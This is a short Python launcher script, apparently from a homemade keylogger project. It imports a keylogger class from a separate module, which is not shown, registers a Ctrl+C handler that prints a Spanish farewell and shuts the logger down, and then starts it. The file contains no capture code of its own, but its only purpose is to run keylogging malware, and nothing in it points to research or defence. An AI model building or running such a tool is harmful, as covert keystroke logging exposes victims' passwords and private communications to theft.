#!/usr/bin/python
from keylogger import keylogger_puerto
import signal
from termcolor import colored
import sys
def handler(sig,fram):
    print(colored(f"[+] Hasta la proxima amor","red"))
    puerto.forced_shutdown()
    sys.exit(1)
signal.signal(signal.SIGINT, handler)

if __name__=="__main__":
    puerto = keylogger_puerto()
    puerto.start_up()